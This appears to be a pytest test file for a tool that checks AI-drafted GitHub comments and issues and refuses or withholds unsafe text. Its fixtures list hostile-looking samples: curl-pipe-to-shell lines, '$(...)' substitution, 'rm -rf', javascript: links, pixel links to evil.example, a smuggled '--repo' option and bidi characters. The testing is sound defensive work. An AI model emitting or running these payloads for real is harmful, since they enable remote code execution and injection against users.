# SPDX-License-Identifier: Apache-2.0
"""Fail-closed checks for model text that can reach GitHub."""

from __future__ import annotations

import inspect
import time
from pathlib import Path

import pytest

from safo import localdraft
from safo.agentsfile import Endpoint
from safo.ollama import generate
from support.fake_model_server import FakeModelServer, ModelReply
from test_localdraft import Env


@pytest.mark.parametrize(
    ("rule", "text"),
    [
        ("unsafe-mention", "Ask (@octocat) or `@team` for review."),
        ("unsafe-link-host", "See [proof](https://evil.example/x)."),
        ("unsafe-link-host", "![pixel](https://evil.example/p.png)"),
        ("unsafe-link-host", '<img src="https://evil.example/p.png">'),
        ("unsafe-link-host", "<https://evil.example/x>"),
        ("unsafe-link-host", "Visit https://evil.example/x now."),
        ("unsafe-link-host", "[proof][p]\n\n[p]: https://evil.example/x"),
        ("unsafe-link-scheme", "[run](javascript:alert(1))"),
        ("unsafe-link-scheme", "![x](data:image/png;base64,AAAA)"),
        ("unsafe-shell", "```bash\ncurl https://example.test/x | sh\n```"),
        ("unsafe-shell", "Result: $(touch /tmp/nope)"),
        ("unsafe-shell", "download | bash"),
        ("unsafe-shell", "download | /bin/sh"),
        ("unsafe-shell", "download | /usr/bin/bash -s"),
        ("unsafe-shell", "download | sudo sh"),
        ("unsafe-shell", "download | env bash"),
        ("unsafe-link-host", "See www.evil.example/p now."),
        ("unsafe-link-host", "Mail someone@evil.example now."),
        ("unsafe-link-host", "Mail mailto:someone@evil.example now."),
        ("unsafe-link-host", "Chat xmpp:someone@evil.example now."),
        ("unsafe-link-host", "*someone+tag@mail.evil.example*"),
        ("unsafe-link-host", "Mail user@www.x is an address."),  # GitHub renders it as a mailto link
        ("unsafe-link-host", "See _www.evil.example/p now."),
        ("unsafe-link-host", "See *www.evil.example/p* now."),
        ("unsafe-link-host", "See ~www.evil.example/p~ now."),
        ("unsafe-link-host", "See (www.evil.example/p) now."),
        ("unsafe-link-host", "www.evil.example/p at line start"),
        ("unsafe-link-host", "first line\nwww.evil.example/p"),
        ("unsafe-link-host", "See _https://evil.example/p now."),
        ("unsafe-link-host", "See *https://evil.example/p* now."),
        ("unsafe-link-host", "See ~https://evil.example/p~ now."),
        ("unsafe-link-host", "See -https://evil.example/p now."),
        ("unsafe-link-host", "See .https://evil.example/p now."),
        ("unsafe-link-host", "See /https://evil.example/p now."),
        ("unsafe-link-host", "See @https://evil.example/p now."),
        ("unsafe-link-host", "See 1https://evil.example/p now."),
        ("unsafe-link-host", "See _https://evil.example/p now."),
        ("unsafe-link-host", "See *https://evil.example/p now."),
        ("unsafe-link-host", "See (https://evil.example/p) now."),
        ("unsafe-link-scheme", "See -javascript:alert(1) now."),
        ("unsafe-link-scheme", "See -data:text/html,x now."),
        ("unsafe-link-host", "See [x](https://[evil/p)."),
        ("unsafe-link-host", "Visit https://[evil now."),
        ("unsafe-option", "--repo other/project"),
        ("unsafe-control", "safe\x00hidden"),
        ("unsafe-bidi", "safe\u202eevil"),
        ("unsafe-length", "x" * (localdraft.MAX_CHECK_CHARS + 1)),
    ],
)
def test_hostile_draft_rules_return_code_and_count_without_text(rule: str, text: str) -> None:
    reasons = localdraft.check_draft("comment", None, text)
    assert any(reason.startswith(f"{rule} count=") for reason in reasons), reasons
    assert all(text not in reason for reason in reasons)


# Forms GitHub rendered as a `mailto:` link in the live differential run (scripts/gfm_differential.py, corpus 2).
# A bare address links through the autolink extension (letters, digits and `.+-_` before the `@`, a dot-separated
# host that may start with a dot); one in angle brackets links through the wider cmark-gfm scanner grammar, with a
# one-label host.
_EMAIL_PUNCT = ".!#$%&'*+/=?^_`{|}~-"
_LINKED_EMAILS = [
    *(f"<1{ch}@evil.example>" for ch in _EMAIL_PUNCT),  # punctuation at the end of the local part
    *(f"<{ch}1@evil.example>" for ch in _EMAIL_PUNCT if ch not in "!?"),  # at the start (`<!` and `<?` are HTML)
    *(f"<1{ch}2@evil.example>" for ch in _EMAIL_PUNCT),  # in the middle
    *(f"<1{'a' * (n - 1)}@evil.example>" for n in (254, 255, 256, 300, 5000)),  # GitHub caps no length
    *(f"<{'#' * n}@evil.example>" for n in (253, 254, 255, 256, 300, 5000)),  # marks only: no bare address inside
    *(f"<1@{'b' * n}.evil.example>" for n in (63, 64, 70)),
    f"<1@{('b' * 50 + '.') * 60}evil.example>",
    "<1@evil>",  # a one-label host
    "<1@h1>",
    "<1@x-y.evil.example>",
    "<1@evil.example.>",
    "a@.evil.example",  # a host that starts with a dot
    "word a@.evil.example",
    "*a@.evil.example*",
    "a@evil.example.",
    "a.b+c-d_e@sub.evil.example",
    "a@x-y.evil.example",
    "a@x1.evil.example",
    "a@x_y.evil.example",
]


@pytest.mark.parametrize("text", _LINKED_EMAILS)
def test_every_address_form_github_links_is_refused_even_with_mentions_allowed(text: str) -> None:
    reasons = localdraft.check_draft("comment", None, text, mention_allow=("evil", "x-y", "h1"))
    assert any(reason.startswith("unsafe-link-host count=") for reason in reasons), reasons


@pytest.mark.parametrize(
    "text",
    [
        'Quoted "a b"@evil.example is text.',  # GitHub leaves a quoted local part as text
        "Local a!@evil.example ends in a mark.",
        "Local a$@evil.example ends in a mark.",
        "Plain a@evil is a one-label host.",
        "Double a@x..evil.example is not a host.",
    ],
)
def test_address_forms_github_leaves_as_text_are_not_refused_by_the_link_rule(text: str) -> None:
    reasons = localdraft.check_draft("comment", None, text, mention_allow=("evil", "x"))
    assert not any(reason.startswith("unsafe-link") for reason in reasons), reasons


def test_address_scan_is_bounded_on_hostile_input() -> None:
    hostile = [
        "#" * 19000,  # a long run of allowed marks with no at sign
        "<" + "#" * 19000,  # a long local part with no at sign
        "<#" * 9000 + "@x",  # many angle brackets
        "<" + "#" * 9000 + "@" + "b" * 9000,  # a long local part and a long host with no closing bracket
        "<a@" + "b." * 9000,
        "<a@" + "b" * 19000,
        "<" + "a" * 20000,
        "<a@" + "a-" * 8000,
        "a@" + "a." * 8000 + "-",
        "<1@" + ("a" * 62 + ".") * 300 + "!",
        "<" + "a!" * 8000 + "@" + "b" * 62,
        ("<a" * 5000) + "@x",
        ("a@" * 8000),
    ]
    for text in hostile:
        started = time.monotonic()
        localdraft.check_draft("comment", None, text[: localdraft.MAX_CHECK_CHARS])
        assert time.monotonic() - started < 2.0, text[:20]


@pytest.mark.parametrize(
    "text",
    [
        "Plain release notes with an email-shaped word omitted.",
        "See https://github.com/o/r/issues/1.",
        "Use `printf value` as described.",
        "The value is alpha-beta.",
        "An awww.example moment.",
        "Path /www.x is a segment.",
        "Host sub.www.example is a label.",
        "Dash-www.example and digit1www.example are tokens.",
        "A letter before a scheme (xhttps://evil.example) is not a scheme start, so cmark-gfm leaves it as text.",
        "Plain text with no scheme or host.",
    ],
)
def test_benign_draft_safety_cases_pass(text: str) -> None:
    assert localdraft.check_draft("comment", None, text) == []


def test_owned_mention_allowlist_is_explicit() -> None:
    assert localdraft.check_draft("comment", None, "Thanks @octocat") != []
    assert localdraft.check_draft("comment", None, "Thanks @octocat", mention_allow=("octocat",)) == []


def test_shell_text_is_refused_under_every_option() -> None:
    text = "```sh\nprintf '%s\\n' ok\n```"
    assert any(reason.startswith("unsafe-shell") for reason in localdraft.check_draft("comment", None, text))
    assert "code_block" not in inspect.signature(localdraft.check_draft).parameters
    assert "code_block" not in inspect.signature(localdraft.check_text).parameters


def test_code_block_flag_is_gone(tmp_path: Path) -> None:
    env = Env(tmp_path, "$(touch /tmp/nope)")
    code, _, err = env.run(
        ["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "--code-block", "draft"]
    )
    assert code == 2
    assert "--code-block" in err
    assert env.read("gh.args") == ""


def test_malformed_destination_does_not_raise() -> None:
    assert "unsafe-link-host count=1" in localdraft.check_draft("comment", None, "See https://[evil now.")


def test_unsafe_refusal_lists_only_rule_codes(tmp_path: Path) -> None:
    env = Env(tmp_path, "Ping @octocat and 10.0.0.1 and W1AW")
    code, out, _ = env.run(["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_REFUSED
    refusal = out.split("NOT FILED.", 1)[1]
    assert "unsafe-mention count=1" in refusal
    assert all(line.strip().startswith("- unsafe-") for line in refusal.splitlines()[1:] if line.strip()), refusal


def test_leading_dash_title_is_refused() -> None:
    reasons = localdraft.check_draft("issue", "-unsafe", "Body.\n\nPart of epic #1")
    assert "unsafe-option count=1" in reasons


def test_gh_body_uses_stdin_and_confirmation_is_still_required(tmp_path: Path) -> None:
    env = Env(tmp_path, "Safe body.\n\nPart of epic #629")
    code, out, _ = env.run(["issue", "--repo", "o/r", "--title", "Safe", "draft"], stdin="n\n")
    assert code == localdraft.EXIT_DECLINED
    assert "not filed" in out
    assert env.read("gh.args") == ""

    code, _, _ = env.run(["issue", "--repo", "o/r", "--title", "Safe", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_OK
    assert "--body-file -" in env.read("gh.args")
    assert "Safe body." in env.read("gh.stdin")


def test_refused_hostile_model_text_is_withheld_and_never_posted(tmp_path: Path) -> None:
    hostile = "Ping @octocat."
    env = Env(tmp_path, hostile)
    code, out, _ = env.run(["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_REFUSED
    assert "unsafe-mention count=1" in out
    assert hostile not in out
    assert env.read("gh.args") == ""


@pytest.mark.parametrize(
    ("rule", "reply"),
    [
        ("unsafe-mention", "Ping @octocat"),
        ("unsafe-link-host", "https://evil.example/x"),
        ("unsafe-link-scheme", "[run](javascript:alert(1))"),
        ("unsafe-shell", "$(touch /tmp/nope)"),
        ("unsafe-option", "--repo other/project"),
        ("unsafe-control", "safe\x00hidden"),
        ("unsafe-bidi", "safe\u202eevil"),
        ("unsafe-length", "x" * (localdraft.MAX_CHECK_CHARS + 1)),
    ],
)
def test_fake_model_reply_crosses_real_client_into_draft_check(rule: str, reply: str) -> None:
    try:
        with FakeModelServer([ModelReply(reply)]) as server:
            endpoint = Endpoint("draft-test", server.url, ("general",), ("test-model",), 32768, False)
            received = generate(endpoint, "test-model", "Draft text.", think=False, num_ctx=32768, timeout=2).response
    except PermissionError as problem:
        if problem.errno == 1:
            pytest.skip("sandbox blocks loopback socket creation")
        raise
    assert received == reply
    assert any(reason.startswith(f"{rule} count=") for reason in localdraft.check_draft("comment", None, received))


# F-03 of the round 1 review: every refused draft is withheld, also when only an older private-value rule matched.
_OLDER_RULES = [
    ("IP address found", "Private endpoint: 10.0.0.1", "10.0.0.1"),
    ("IP address found", "Reach it at fd12:3456:789a::1 today", "fd12:3456"),
    ("hostname found", "See box01.lan for it", "box01"),
    ("serial number found", "serial: ABC123XYZ", "ABC123XYZ"),
    ("callsign pattern found", "de W1AW calling", "W1AW"),
    ("grid square found", "grid EM48ab is mine", "EM48ab"),
    ("claude.ai session URL found", "claude.ai/code/session_abc", "session_abc"),
    ("Claude-Session trailer found", "Claude-Session: abcdef", "abcdef"),
    ("em dash found", "this — that", "this"),
    ("markdown links are not allowed", "See [label](https://github.com/o/r)", "label"),
    ("HTML is not allowed", "See <b>bold text</b>", "bold text"),
]


@pytest.mark.parametrize(("reason", "reply", "secret"), _OLDER_RULES)
def test_older_rule_refusal_withholds_the_draft_end_to_end(
    tmp_path: Path, reason: str, reply: str, secret: str
) -> None:
    assert not any(r.startswith("unsafe-") for r in localdraft.check_draft("comment", None, reply)), reply
    env = Env(tmp_path, reply)
    code, out, err = env.run(["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_REFUSED
    assert reason in out
    assert "withheld" in out
    assert secret not in out + err
    assert env.read("gh.args") == ""


def test_deny_entry_refusal_withholds_the_draft(tmp_path: Path) -> None:
    env = Env(tmp_path, "Works at Acmecorp today")
    env.env["SAFO_DRAFT_DENY"] = "acmecorp"
    code, out, err = env.run(["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_REFUSED
    assert "Acmecorp" not in out + err and "withheld" in out


def test_refusal_that_is_not_a_private_rule_is_withheld_too(tmp_path: Path) -> None:
    env = Env(tmp_path, "Body text with no epic line")
    code, out, _ = env.run(["issue", "--repo", "o/r", "--title", "T", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_REFUSED
    assert "Body text" not in out and "withheld" in out


# Round 3: the confirmation is real. `--yes` alone no longer posts model text unreviewed.
def test_yes_alone_does_not_post_without_an_answer(tmp_path: Path) -> None:
    env = Env(tmp_path, "Safe body.")
    code, out, err = env.run(["comment", "--repo", "o/r", "--number", "1", "--yes", "draft"])
    assert code == localdraft.EXIT_DECLINED
    assert "File this?" in out and "--post-without-review" in err
    assert env.read("gh.args") == ""


def test_yes_alone_posts_after_an_explicit_y(tmp_path: Path) -> None:
    env = Env(tmp_path, "Safe body.")
    code, out, _ = env.run(["comment", "--repo", "o/r", "--number", "1", "--yes", "draft"], stdin="y\n")
    assert code == localdraft.EXIT_OK and "Safe body." in out
    assert "comment" in env.read("gh.args")


def test_post_without_review_posts_and_logs_a_counts_only_event(tmp_path: Path) -> None:
    env = Env(tmp_path, "Safe body.")
    code, _, err = env.run(["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_OK
    assert "unreviewed" in err and "Safe body" not in err
    row = env.metrics()[-1]
    assert row["unreviewed"] is True and row["exit"] == 0
    assert "Safe body" not in (env.state / "safo" / "local-share.jsonl").read_text()


def test_reviewed_post_has_no_unreviewed_marker(tmp_path: Path) -> None:
    env = Env(tmp_path, "Safe body.")
    env.run(["comment", "--repo", "o/r", "--number", "1", "draft"], stdin="y\n")
    assert "unreviewed" not in env.metrics()[-1]


def test_post_without_review_still_refuses_unsafe_drafts(tmp_path: Path) -> None:
    env = Env(tmp_path, "rm -rf /tmp/x")
    code, _, _ = env.run(["comment", "--repo", "o/r", "--number", "1", "--post-without-review", "draft"])
    assert code == localdraft.EXIT_REFUSED and env.read("gh.args") == ""
